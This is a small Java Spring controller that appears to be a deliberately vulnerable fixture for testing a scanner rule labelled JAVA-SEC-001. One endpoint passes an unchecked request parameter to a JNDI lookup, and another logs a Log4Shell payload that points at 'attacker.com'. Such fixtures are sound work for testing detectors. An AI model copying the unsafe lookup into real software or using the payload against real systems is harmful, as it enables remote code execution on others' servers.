package com.example.vulnerable;

import javax.naming.InitialContext;
import javax.naming.NamingException;
import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Logger;
import org.springframework.web.bind.annotation.*;

@RestController
@RequestMapping("/jndi")
public class Log4jJndiController {
    private static final Logger logger = LogManager.getLogger(Log4jJndiController.class);

    @GetMapping("/lookup")
    public void doLookup(@RequestParam("uri") String uri) throws NamingException {
        InitialContext ctx = new InitialContext();
        ctx.lookup(uri); // JAVA-SEC-001 Finding
    }

    @PostMapping("/log")
    public void logInput() {
        logger.error("${jndi:ldap://attacker.com/exploit}"); // JAVA-SEC-001 Finding
    }
}
